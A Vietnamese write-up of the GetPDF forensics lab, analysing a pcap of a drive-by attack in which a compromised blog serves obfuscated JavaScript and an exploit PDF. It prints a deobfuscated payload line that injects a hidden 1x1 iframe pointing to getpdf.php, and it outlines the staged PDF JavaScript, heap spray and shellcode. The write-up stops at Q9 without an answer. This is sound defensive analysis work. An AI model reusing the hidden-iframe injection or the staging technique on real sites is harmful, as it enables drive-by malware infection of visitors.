# GetPDF Lab

## 1. Bối cảnh 

PDF là định dạng tài liệu được dùng phổ biến nhất để trao đổi thông tin trực tuyến. Chính sự phổ biến này khiến tội phạm mạng lợi dụng nó để phát tán mã độc đến người dùng thiếu cảnh giác. Khả năng tạo file PDF độc hại để phát tán mã độc đã được tích hợp trong nhiều exploit kit, và vì người dùng thường ít đề phòng khi mở PDF nên đây trở thành một vector tấn công hiệu quả.

Bài Lab cung cấp file bắt gói lala.pcap chứa lưu lượng mạng của một cuộc tấn công PDF độc hại điển hình: một người dùng mở trang web đã bị chiếm quyền, trang này chuyển hướng trình duyệt tới URL của một file PDF độc hại. Khi plug-in PDF của trình duyệt mở file, phiên bản Adobe Acrobat Reader chưa được vá bị khai thác, từ đó mã độc được tải xuống và cài đặt âm thầm lên máy người dùng.

Nhiệm vụ của mình là đóng vai chuyên viên SOC: phân tích lưu lượng mạng và file PDF độc hại để dựng lại diễn biến cuộc tấn công, xác định các IOCs cùng cách khai thác, từ đó trả lời các câu hỏi của bài.

## 2. Điều tra 

### Q1: How many URL path(s) are involved in this incident?

- Đầu tiên mình sẽ liệt kê toàn bộ các gói tin yêu cầu HTTP (`http.request`) trong tệp `lala.pcap` bằng `tshark`: `tshark -r lala.pcap -Y "http.request" -T fields -e frame.number -e http.request.method -e http.request.uri`

<img width="1050" height="187" alt="image" src="https://github.com/user-attachments/assets/3965bf5c-e6ba-4e39-b53b-d03a06ff4418" />

- Kết quả ghi nhận tổng cộng 7 yêu cầu HTTP `GET`
- Sau đó mình thực hiện loại bỏ đường dẫn trùng lặp để đếm số lượng đường dẫn duy nhất: `tshark -r lala.pcap -Y "http.request" -T fields -e http.request.uri | sort -u | nl`

<img width="800" height="167" alt="image" src="https://github.com/user-attachments/assets/fd94da71-9d01-42ec-849c-01786ce9c39a" />

- Kết quả cho thấy tổng cộng có `6` đường dẫn URL riêng biệt liên quan đến sự cố này.

### Q2: What is the URL which contains the JS code?

- Mình mở tệp `lala.pcap` bằng Wireshark và nhập bộ lọc hiển thị `http` để quan sát toàn bộ luồng giao tiếp web.

<img width="1917" height="988" alt="image" src="https://github.com/user-attachments/assets/9ee21427-a89c-405f-a40f-57208bb5cf94" />

- Mình chọn gói tin số `9` (`GET /forensic_challenge/ HTTP/1.1`) sau đó xem HTTP Stream** (`tcp.stream eq 0`).

<img width="1917" height="1015" alt="image" src="https://github.com/user-attachments/assets/e62df2ab-5141-403d-9971-41d97881c989" />

- Quan sát chuỗi chuyển hướng và phản hồi trên cùng phiên kết nối HTTP/1.1 (`Connection: keep-alive`) mình thấy được

  -  Yêu cầu ban đầu tại gói tin số `6` (`GET /forensic_challenge`) nhận mã phản hồi `301 Moved Permanently` (gói số `8`) với header `Location: http://blog.honeynet.org.my/forensic_challenge/`.
  -  Yêu cầu tiếp theo tại gói tin số `9` truy cập đúng đường dẫn có dấu gạch chéo cuối: `GET /forensic_challenge/ HTTP/1.1, Host: blog.honeynet.org.my` 

### Q3: What is the URL hidden in the JS code?

- Trong cửa sổ Follow HTTP Stream ở Q2 mình tiếp tục mở phần phản hồi `HTTP/1.1 200 OK` (`Content-Type: text/html`) ứng với yêu cầu `GET /forensic_challenge/` từ `http://blog.honeynet.org.my/forensic_challenge/`.
Copy phần mã JavaScript bị làm rối nằm giữa cặp thẻ `<script>...</script>`.

<img width="1887" height="576" alt="image" src="https://github.com/user-attachments/assets/bafea78f-2902-44e1-a5c7-1d14561c2875" />

- Mã độc chèn biến rác (`XayeZebah`, `ZavevTa`, `XadHef`, `GebJep`, `MaqTa`) và tính toán các tham số (`DexeTelae = 1`, `KesXanavn = 16`, `BeZao = 0`, `FeceSabejo = 2`) nhằm che giấu logic thật. Sau đó dùng `.replace()` kết hợp biểu thức chính quy để khôi phục hai hàm `eval` (gán qua biến `GaDemee`) và `fromCharCode` (gán qua biến `SeWajec`).

- Tách chuỗi văn bản dài thành mảng từ (`DayahDet`); vòng lặp duyệt từng cặp 2 từ liền kề, lấy `(độ dài từ - 1)` đổi sang hệ cơ số 16 (`KesXanavn = 16`) ghép thành mã ASCII cho từng ký tự, lưu vào biến `ZeJexn` rồi thực thi qua `eval`.
- Mình tiến hành dùng Developer Tools (`F12`) → Console, đổi lời gọi thực thi cuối (`GaDemee(ZeJexn);`) thành `console.log(ZeJexn);` để in chuỗi gốc mà không chèn khung ẩn hay tải tệp.

<img width="1567" height="427" alt="image" src="https://github.com/user-attachments/assets/036bcb35-7419-41c4-8c5e-ff2dd6d8ede8" />

- Kết quả in ra là câu lệnh chèn khung `<iframe>` ẩn kích thước `1x1`: `document.write('<iframe scrolling="no" width="1" height="1" border="0" frameborder="0" src="[http://blog.honeynet.org.my/forensic_challenge/getpdf.php](http://blog.honeynet.org.my/forensic_challenge/getpdf.php)"></iframe>')`.

### Q4: What is the MD5 hash of the PDF file contained in the packet?

- Mình tiến hành trích xuất file `fcexploit.pdf` ra ngoài và tính mã băm MD5 của tệp thì thu được kết quả là `659cf4c6baa87b082227540047538c2a`


### Q5: How many object(s) are contained inside the PDF file?

- Sau khi trích xuất tệp `fcexploit.pdf` mình tiến hành kiểm tra số lượng đối tượng (`obj`) bên trong tệp bằng lệnh `grep`: `grep -c -E "^[0-9]+ [0-9]+ obj" fcexploit.pdf`

<img width="511" height="75" alt="image" src="https://github.com/user-attachments/assets/104850b5-cf34-4d41-9b7b-dd4cbecb41ca" />


- Kết quả đếm được trong tệp là `19`.

### Q6: How many filtering schemes are used for the object streams?

- Trong định dạng PDF, các luồng dữ liệu (`stream`) thường được nén hoặc mã hóa thông qua thuộc tính `/Filter` nhằm giảm kích thước và che giấu nội dung thực thi bên trong.
- Mình sẽ sử dụng lệnh `strings` kết hợp `grep` để trích xuất các dòng khai báo bộ lọc từ tệp `fcexploit.pdf`: `strings fcexploit.pdf | grep -i -E "/Filter|Decode"` .

<img width="677" height="167" alt="image" src="https://github.com/user-attachments/assets/2aa40592-db2f-4229-a7f3-b2fa8fb1035e" />

- Kết quả trả về 4 dòng khai báo giống nhau cho các luồng đối tượng trong tệp:

### Q7: What is the number of the 'object stream' that might contain malicious JS code?

- Mình sử dụng `strings` kết hợp `grep` trên Kali Linux để tìm các đối tượng liên quan đến việc kích hoạt và thực thi JavaScript bên trong `fcexploit.pdf`: `strings fcexploit.pdf | grep -C 3 -i "JavaScript"` .

<img width="831" height="212" alt="image" src="https://github.com/user-attachments/assets/c2f5550e-b236-4975-8b24-17dc6bd22fd2" />


- Kết quả cho thấy đối tượng `4 0 obj` định nghĩa hành động `/Action` kiểu `/JavaScript` và trỏ tới đối tượng số `5` thông qua tham chiếu `/JS 5 0 R`:

- Cuối cùng mình đối chiếu `5 0 obj` xác nhận đây là `object stream` chứa đoạn mã JavaScript độc hại đã bị làm rối.

<img width="627" height="146" alt="image" src="https://github.com/user-attachments/assets/65455dd6-f12b-4aae-ae97-22a145ee2c3f" />

### Q8: Analyzing the PDF file. What 'object-streams' contain the JS code responsible for executing the shellcodes? The JS code is divided into two streams. Format: two numbers separated with ','. Put the numbers in ascending order

- Đầu tiên mình sẽ sử dụng `pdf-parser` chạy trên môi trường Python 2  để giải mã 4 lớp bộ lọc của đối tượng `5 0 obj`: `python2 /usr/bin/pdf-parser -f -o 5 fcexploit.pdf`

<img width="1712" height="335" alt="image" src="https://github.com/user-attachments/assets/034be81b-b84f-45fb-90e8-a3b158bd4aba" />

- Nội dung giải nén bên trong `5 0 obj` là đoạn JavaScript giai đoạn 1: Đoạn mã này đồng bộ và lấy danh sách chú thích trên trang đầu tiên (`app.doc.getAnnots({nPage:0})`), đọc trường metadata `/Title` (`this.info.title`), tách chuỗi theo dấu phân cách `U_155bf62c9aU_7917ab39`, chuyển từng khối hex sang ký tự ASCII bằng `String.fromCharCode("0x" + ...)` rồi thực thi mã JavaScript tầng 2 qua `app.eval(S5)`.

- Trong cấu trúc trang `3 0 obj`, mảng chú thích được khai báo là `/Annots [ 6 0 R 8 0 R ]`. Mình tiến hành iểm tra chi tiết `6 0 obj` và `8 0 obj` cho thấy thuộc tính `/Subj` của chúng lần lượt tham chiếu tới hai `object stream` là `7 0 obj` và `9 0 obj`.

<img width="718" height="602" alt="image" src="https://github.com/user-attachments/assets/3ef67587-5946-4ae4-a2a9-c2d687611cbb" />

-  Mình giải mã trực tiếp hai luồng `7` và `9` bằng `pdf-parser` xác nhận dữ liệu bên trong chứa hai phần của đoạn mã JavaScript giai đoạn 3 (được mã hóa bằng các chuỗi đánh dấu `89af50d...` và `X_17844743X_170987743...`) chịu trách nhiệm dàn dựng bộ nhớ (heap spray) và thực thi shellcode:

<img width="1711" height="757" alt="image" src="https://github.com/user-attachments/assets/c058fd72-aeca-42fc-b6ac-170a75627597" />

<img width="1718" height="707" alt="image" src="https://github.com/user-attachments/assets/80fbadf8-ffb3-4599-84bc-dd48719a3499" />

### Q9: The JS code responsible for executing the exploit contains shellcodes that drop malicious executable files. What is the full path of malicious executable files after being dropped by the malware on the victim machine?


